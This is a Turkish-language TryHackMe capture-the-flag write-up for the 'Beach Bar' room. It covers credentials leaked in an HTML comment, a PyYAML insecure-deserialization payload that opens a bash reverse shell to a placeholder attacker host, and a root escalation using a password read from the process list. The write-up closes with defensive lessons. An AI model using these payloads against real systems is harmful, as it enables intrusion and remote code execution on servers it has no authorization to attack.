# 🍹 TryHackMe: Beach Bar — Write-Up

![Platform](https://img.shields.io/badge/Platform-TryHackMe-212C42?style=flat-square&logo=tryhackme&logoColor=white)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=flat-square)
![Category](https://img.shields.io/badge/Category-Web%20Exploitation%20%2F%20Linux%20PrivEsc-blue?style=flat-square)
![Flags](https://img.shields.io/badge/Flags-2%20(web%20%E2%86%92%20root)-3dd6a0?style=flat-square)

---

## 📌 Genel Bakış

* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Oda:** Beach Bar
* **Kategori:** Web İstismarı + Linux Yetki Yükseltme
* **Temel Konseptler:**
  * Kaynak kod analizi — HTML yorumunda sızan kimlik bilgisi
  * **YAML insecure deserialization → RCE** (`yaml.load()` güvensiz kullanımı, PyYAML)
  * Reverse shell ile foothold
  * **Process listesinde sızan şifre** (`ps` ile komut satırı argümanı okuma) → `su` ile root

---

## 📖 Senaryo

**Beach Bar**, bir sahil barının DJ/jukebox yönetim paneli. Panel üzerinden "playlist" dosyaları (YAML) içeri aktarılabiliyor. Tema şirin ama arkadaki Flask uygulaması, kullanıcıdan gelen YAML'ı **güvensiz** parse ediyor — işte asıl zafiyet burada.

Hedef: web'den root'a uzanan 2 flag.

```mermaid
graph LR
    A["🔍 Recon<br/>nmap"] --> B["🌐 Web Enum<br/>login kaynağı → dj/dj"]
    B --> C["🎣 Foothold<br/>YAML yaml.load() → RCE<br/>reverse shell (bartender) 🚩F1"]
    C --> D["👑 Privesc<br/>jukeboxd → ps'te şifre<br/>→ su root 🚩F2"]
```

---

## 🛠️ Aşama Aşama Çözüm

### 1. Seviye: Keşif (Reconnaissance)

```bash
nmap -sV -sC <TARGET_IP>
```

```text
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu
80/tcp open  http    gunicorn
|_http-title: Beach Bar // Sign in
|_Requested resource was /login
|_http-server-header: gunicorn
```

* **`gunicorn`** → arkada **Python / Flask** var. (Varsayılan 404/400 hata sayfaları birebir Werkzeug/Flask şablonu.)
* Site `/`'tan `/login`'e yönlendiriyor, `Vary: Cookie` → **session cookie** tabanlı oturum.
* SSH açık ama elimizde kimlik bilgisi yok → şimdilik kapalı kapı.

> 📌 Not: `Server:` başlığı sunucu yazılımını (dolayısıyla dili) ele verir. `gunicorn/uvicorn/uWSGI` = Python, `Express` = Node, `Tomcat` = Java... Hata sayfasının HTML'i de **framework'ün** parmak izidir. (Pratik araç: `whatweb <url>` veya Wappalyzer eklentisi.)

### 2. Seviye: Web Enumerasyonu — Kaynakta Sızan Şifre

`http://<TARGET_IP>/login` → sayfa kaynağına (`Ctrl+U`) bakınca geliştiricinin unuttuğu bir **"staff note"** HTML yorumu:

```html
<!--
  staff note: the demo DJ login is still enabled for the soft opening.
  dj / dj  -- swap this before the season starts (ticket BAR-7)
-->
```

> 🧑 **Kullanıcı adı:** `dj`  🔑 **Şifre:** `dj`

İstemci tarafına (tarayıcıya giden HTML'e) sır gömmek klasik bir hatadır — kullanıcı görmez ama `Ctrl+U` yapan herkes görür. Bu bilgiyle giriş yapıyoruz.

### 3. Seviye: Foothold — YAML Deserialization (RCE)

Giriş sonrası **"Import playlist"** sayfası: *"Paste a playlist (YAML) or upload a .yml set."* — bir YAML girdi kutusu.

**Açık:** Uygulama gelen YAML'ı `yaml.load()` ile **güvensiz** parse ediyor (PyYAML, `SafeLoader` yok). PyYAML, özel etiketlerle Python nesnesi üretebildiği için `!!python/object/apply:os.system` ile **komut çalıştırılır**. (Pickle deserialization ile aynı aile: *"benden yetkili bir parser, benim verdiğim girdiyi çalıştırıyor mu? → RCE"*.)

**Doğrulama (opsiyonel):** Girdi kutusuna aşağıyı verince sayfa ~5 sn donuyorsa, güvensiz loader kesin.

```yaml
!!python/object/apply:time.sleep [5]
```

**Reverse shell:**

```bash
# AttackBox: dinleyici
nc -lvnp 4444
```

```yaml
# Playlist YAML kutusuna yapıştır + gönder
!!python/object/apply:os.system ["bash -c 'bash -i >& /dev/tcp/<ATTACKBOX_IP>/4444 0>&1'"]
```

Shell düşer → host üzerindeyiz (container değil). Uygulama `bartender` kullanıcısı olarak çalıştığından shell de `bartender`:

```text
bartender@tryhackme-2404:/$ id
uid=1000(bartender) gid=1000(bartender) groups=1000(bartender)
```

Shell'i hemen stabilize et:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

> 🚩 **Flag 1 (user)** — `/home/bartender/user.txt`

### 4. Seviye: Privesc — Process'te Sızan Şifre → Root

**Enumerasyon:**
* `sudo -l` → `bartender`'ın şifresini soruyor, bilmiyoruz → sudo yolu kapalı.
* `/home/ubuntu/` → `.ssh`, `.bash_history`, `.viminfo` hepsi `ubuntu`'ya ait ve `600/700` → `bartender` **okuyamaz** (bu bir **dosya izni** engeli; komut değiştirmek — `less`/`head` — işe yaramaz, **kullanıcı** değiştirmek gerekir).
* Uygulama dizini: `/opt/beach-bar/` → `webapp/` (Flask kodu, `bartender`), `venv/` (root), **`jukeboxd/`** (daemon, grup `ubuntu`).

**Asıl ipucu — `jukeboxd.py` (herkese okunabilir, `644`):**

```python
parser.add_argument("--stream-pass", required=True, help="stream backend password")
```

Bu daemon çalışırken **zorunlu bir şifre argümanı** alıyor. **Komut satırı argümanları tüm kullanıcılara açıktır** (`ps`). Yani şifre, process listesinde düz metin:

```bash
ps auxww | grep -i juke
```

```text
root  617 ... /opt/beach-bar/jukeboxd/jukeboxd.py --stream-pass Sunset********** --bitrate 320k
```

> ⚠️ Daemon'u **root** çalıştırıyor ve şifreyi komut satırına yazmış — yani bu **root'un şifresi** (ve `ps` ile herkes okuyabilir). Şifre tekrar kullanımı + açık process listesi = ölümcül kombinasyon.

**Root'a geç** — bulunan şifreyle doğrudan `su root`:

```bash
su root
# Password: <ps'ten okunan stream-pass>
```

```text
root@tryhackme-2404:~# id
uid=0(root) gid=0(root) groups=0(root)
```

> 🚩 **Flag 2 (root)** — `/root/root.txt` 👑

> 💡 Not: `su` hedef kullanıcının şifresini ister; `sudo` ise **mevcut kullanıcının** şifresini. `bartender`'ın şifresi elimizde olmadığı için `sudo` bir çıkmazdı — ilerleme `su root` ile geldi.

---

## 📊 Özet Tablosu

| Aşama | Zafiyet | Teknik | Sonuç |
| :--- | :--- | :--- | :--- |
| Enum | İstemci tarafında sır | Login kaynağındaki HTML yorumu (`dj/dj`) | Panele giriş |
| Foothold | YAML insecure deserialization (`yaml.load()`) | `!!python/object/apply:os.system` → reverse shell | `bartender` 🚩F1 |
| Privesc | Komut satırında şifre (`--stream-pass`) | `ps auxww` ile şifre okuma → `su root` | **root** 🚩F2 |

---

## 💡 Çıkarımlar

* **İstemciye asla sır gömme.** Demo kimlik bilgisi HTML yorumunda açıkça duruyordu — `Ctrl+U` yapan herkes görür.
* **Deserialization = RCE.** `yaml.load()` (veya pickle) gibi "veriden nesne/kod üreten" parser'lara kullanıcı girdisi vermek doğrudan kod çalıştırmaya götürür. Çözüm: `yaml.safe_load()` / allow-list.
* **Şifreyi asla komut satırına yazma.** Komut satırı argümanları `ps` ile **tüm kullanıcılara** açıktır. Sırlar env değişkeni ya da izni kısıtlı dosyada tutulmalı. Burada root, şifresini düpedüz process listesinde sızdırdı.
* **Şifre tekrar kullanımı tehlikelidir.** "Stream backend" şifresi aynı zamanda root'un şifresiydi — bir yerde sızan şifre her kapıda denenir.
* **Engelin türünü tanı.** "Permission denied" bir *komut filtresi* değil, *dosya izni* olduğunda araç değiştirmek (cat→less) işe yaramaz; **kullanıcı** değiştirmek gerekir.

---

## 🚩 Flag'ler

> Flag değerleri **bilerek gizlenmiştir** — spoiler olmasın, herkes kendi çözsün. Aşağıda yalnızca **konumları** verilmiştir.

| # | Konum | Değer |
| :--- | :--- | :--- |
| 1 | `/home/bartender/user.txt` | 🚩 *gizli* |
| 2 | `/root/root.txt` (root) | 🚩 *gizli* |

---
[← Ana Sayfaya Dön](../../README.md)
